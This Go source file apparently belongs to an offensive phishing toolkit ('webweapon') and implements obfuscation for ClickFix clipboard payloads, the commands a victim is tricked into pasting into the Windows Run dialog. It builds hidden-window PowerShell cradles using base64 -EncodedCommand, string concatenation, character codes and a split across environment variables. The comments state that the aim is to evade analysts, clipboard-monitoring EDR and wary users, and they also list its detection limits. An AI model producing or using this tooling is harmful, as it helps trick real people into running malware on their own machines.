package webweapon

import (
	"encoding/base64"
	"fmt"
	"math/rand"
	"sort"
	"strings"
	"unicode/utf16"
)

// Command obfuscation for the ClickFix clipboard payload.
//
// These transform the command the victim pastes, not the page. The point is
// modest and worth stating plainly: a clipboard string that does not contain the
// literal words an analyst (or a clipboard-inspecting EDR, or a user who actually
// reads the Run dialog) would recognise. It is ENCODING, not encryption — every
// form below is trivially reversible, and that is inherent: the shell has to be
// able to run it with no key.
//
// Determinism. Each method takes a seed so output is reproducible for a given
// (command, method, seed). That is what makes the known-answer tests meaningful,
// and a non-zero seed still gives per-build variety where a method has freedom
// (chunk boundaries, variable names).

// Obfuscation selects a transform.
type Obfuscation string

const (
	// ObfNone pastes the command verbatim.
	ObfNone Obfuscation = "none"
	// ObfBase64 wraps it in PowerShell's own -EncodedCommand (UTF-16LE base64).
	ObfBase64 Obfuscation = "base64"
	// ObfConcat splits the command into string chunks joined at runtime.
	ObfConcat Obfuscation = "concat"
	// ObfCharCode rebuilds the command from character codes.
	ObfCharCode Obfuscation = "charcode"
	// ObfMulti layers char-code reconstruction over the base64 form.
	ObfMulti Obfuscation = "multi"
	// ObfEnvSplit stashes the base64 script across two environment variables and
	// reassembles them. This is ClickMyPayload's method 5 idea, FIXED: the original
	// emitted `powershell -enc ($env:A+$env:B)`, but -EncodedCommand takes a
	// literal and the Run dialog is not a shell, so neither the $env: references
	// nor the parenthesised expression were ever evaluated — PowerShell received
	// the text "($env:A+$env:B)" as its base64 and failed. Here the assembly
	// happens inside a real PowerShell -c, which is what makes it run.
	ObfEnvSplit Obfuscation = "envsplit"
)

// ObfuscationInfo describes a method for the designer UI.
type ObfuscationInfo struct {
	Key   string `json:"key"`
	Label string `json:"label"`
	Note  string `json:"note"`
	// PowerShellOnly marks transforms that produce a PowerShell command line and
	// therefore cannot carry an arbitrary cmd.exe cradle unchanged.
	PowerShellOnly bool `json:"powershellOnly"`
	// Group lets a long catalogue be rendered as <optgroup>s. Only the lure-page style
	// list sets it: a flat dropdown of 28 skins is a list nobody reads to the end.
	// Omitted from the JSON when empty so every other catalogue is unchanged.
	Group string `json:"group,omitempty"`
}

// Obfuscations returns the catalogue in increasing-complexity order.
func Obfuscations() []ObfuscationInfo {
	return []ObfuscationInfo{
		{Key: string(ObfNone), Label: "None (plain command)",
			Note: "Pasted verbatim. Shortest and most readable — also the most readable to the victim and to clipboard telemetry."},
		{Key: string(ObfBase64), Label: "Base64 -EncodedCommand",
			Note:           "PowerShell's own UTF-16LE base64 form. Hides the command text but `-enc` on a command line is itself a strong, widely-detected signal.",
			PowerShellOnly: true},
		{Key: string(ObfConcat), Label: "String concatenation",
			Note:           "Splits the command into chunks joined at runtime and expands %TEMP%-style paths from the environment. Defeats literal substring matching.",
			PowerShellOnly: true},
		{Key: string(ObfCharCode), Label: "Character codes",
			Note:           "Rebuilds the command from a numeric array. No command substring survives; the numeric blob is long and conspicuous.",
			PowerShellOnly: true},
		{Key: string(ObfMulti), Label: "Multi-stage (char codes → base64)",
			Note:           "Char-code reconstruction of the base64 form, run via IEX. Longest and loudest: two decode layers plus IEX is close to a detection signature of its own.",
			PowerShellOnly: true},
		{Key: string(ObfEnvSplit), Label: "Env-var split (base64 across two variables)",
			Note: "Stashes the base64 script in two environment variables and decodes it in-process, so no single long base64 run appears in the clipboard string. " +
				"This is ClickMyPayload's method 5 idea with its bug fixed: the original pasted `-enc ($env:A+$env:B)`, which the Run dialog never expands.",
			PowerShellOnly: true},
	}
}

// ObfuscateRestGaps is the honesty surface for this file, surfaced in the UI.
func ObfuscateRestGaps() []string {
	return []string{
		"Obfuscation here is ENCODING, not encryption: every form is reversible without a key, because the shell must be able to run it. It defeats literal string matching, not analysis.",
		"Everything except `none` emits a PowerShell command line. A cmd.exe cradle is wrapped in PowerShell rather than transformed in place — check the preview if the exact process tree matters.",
		"`-EncodedCommand`/`-enc` and `IEX` are themselves high-signal: Script Block Logging (4104) records the DECODED script regardless of how it arrived, so obfuscation does not hide the command from a host that logs PowerShell properly. See detection/sigma/clickfix_clipboard_run.yml.",
		"A longer clipboard string is more likely to be noticed by a victim who looks at the Run dialog before pressing Enter. `multi` trades stealth-from-tooling for visibility-to-humans.",
		"No AMSI bypass is attempted or implied: the decoded script is scanned exactly as if it had been typed.",
	}
}

// Obfuscate applies a method. An unknown method falls back to ObfNone rather than
// erroring: a lure with a plain command still works, and silently producing
// nothing would be worse.
func Obfuscate(cmd string, m Obfuscation, seed int64) string {
	cmd = strings.TrimSpace(cmd)
	if cmd == "" {
		return ""
	}
	switch Obfuscation(strings.ToLower(strings.TrimSpace(string(m)))) {
	case ObfBase64:
		return psEncoded(cmd)
	case ObfConcat:
		return psConcat(cmd, seed)
	case ObfCharCode:
		return psCharCode(cmd, seed)
	case ObfMulti:
		return psCharCode(psEncoded(cmd), seed)
	case ObfEnvSplit:
		return psEnvSplit(cmd, seed)
	default:
		return cmd
	}
}

// psEncoded renders the command as `powershell -nop -w hidden -enc <b64>`, where
// the base64 is of the UTF-16LE script — the encoding PowerShell itself expects.
func psEncoded(cmd string) string {
	return "powershell -nop -w hidden -enc " + base64.StdEncoding.EncodeToString(utf16LE(cmd))
}

// psConcat splits the command into chunks joined with '+' and reconstructs
// environment-variable references through $env: so no full path literal survives.
// Chunk size is derived from the seed so two builds of the same command differ.
func psConcat(cmd string, seed int64) string {
	r := rand.New(rand.NewSource(seed)) //nolint:gosec // variety, not secrecy
	parts := chunk(expandEnvRefs(cmd), 5+r.Intn(6))
	quoted := make([]string, 0, len(parts))
	for _, p := range parts {
		quoted = append(quoted, "'"+strings.ReplaceAll(p, "'", "''")+"'")
	}
	v := varName(r)
	return fmt.Sprintf("powershell -nop -w hidden -c \"%s=%s;iex %s\"",
		v, strings.Join(quoted, "+"), v)
}

// psCharCode rebuilds the command from a decimal character-code array.
func psCharCode(cmd string, seed int64) string {
	r := rand.New(rand.NewSource(seed)) //nolint:gosec // variety, not secrecy
	codes := make([]string, 0, len(cmd))
	for _, ru := range cmd {
		codes = append(codes, fmt.Sprint(int(ru)))
	}
	v := varName(r)
	return fmt.Sprintf("powershell -nop -w hidden -c \"%s=[string]::Join('',[char[]](%s));iex %s\"",
		v, strings.Join(codes, ","), v)
}

// expandEnvRefs rewrites cmd.exe-style %VAR% references into PowerShell $env:VAR
// so the concatenated form still resolves them, and so the literal path text is
// not present in the clipboard string.
func expandEnvRefs(cmd string) string {
	known := []string{"TEMP", "TMP", "APPDATA", "LOCALAPPDATA", "PUBLIC", "PROGRAMDATA", "USERPROFILE", "WINDIR", "SYSTEMROOT", "COMSPEC"}
	sort.Slice(known, func(i, j int) bool { return len(known[i]) > len(known[j]) })
	for _, k := range known {
		cmd = strings.ReplaceAll(cmd, "%"+k+"%", "$env:"+k)
		cmd = strings.ReplaceAll(cmd, "%"+strings.ToLower(k)+"%", "$env:"+k)
	}
	return cmd
}

// chunk splits s into runs of at most n runes (never splitting a rune).
func chunk(s string, n int) []string {
	if n < 1 {
		n = 1
	}
	rs := []rune(s)
	var out []string
	for i := 0; i < len(rs); i += n {
		end := i + n
		if end > len(rs) {
			end = len(rs)
		}
		out = append(out, string(rs[i:end]))
	}
	return out
}

// varName returns a short, innocuous PowerShell variable name. Drawn from a fixed
// pool so the output stays plausible rather than random-looking, which is itself a
// signal.
func varName(r *rand.Rand) string {
	pool := []string{"$s", "$v", "$t", "$d", "$x", "$c", "$p", "$q"}
	return pool[r.Intn(len(pool))]
}

// utf16LE encodes s as UTF-16LE, the form PowerShell's -EncodedCommand expects.
func utf16LE(s string) []byte {
	u := utf16.Encode([]rune(s))
	out := make([]byte, 2*len(u))
	for i, r := range u {
		out[2*i] = byte(r)
		out[2*i+1] = byte(r >> 8)
	}
	return out
}

// psEnvSplit splits the base64 of the UTF-16LE script across two environment
// variables and decodes it inside a single PowerShell -c, so the assembly really
// happens (see the ObfEnvSplit note for what the original got wrong). The halves
// are set and consumed in the same command, so nothing is left in the environment
// afterwards beyond that process.
func psEnvSplit(cmd string, seed int64) string {
	r := rand.New(rand.NewSource(seed)) //nolint:gosec // variety, not secrecy
	b64 := base64.StdEncoding.EncodeToString(utf16LE(cmd))
	mid := len(b64) / 2
	a, b := strings.ToUpper(jsIdentLetters(r, 6)), strings.ToUpper(jsIdentLetters(r, 6))
	v := varName(r)
	return fmt.Sprintf(
		"powershell -nop -w hidden -c \"$env:%s='%s';$env:%s='%s';"+
			"%s=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($env:%s+$env:%s));iex %s\"",
		a, b64[:mid], b, b64[mid:], v, a, b, v)
}

// jsIdentLetters returns n lowercase letters, used for environment-variable names.
func jsIdentLetters(r *rand.Rand, n int) string {
	out := make([]byte, n)
	for i := range out {
		out[i] = byte('a' + r.Intn(26))
	}
	return string(out)
}
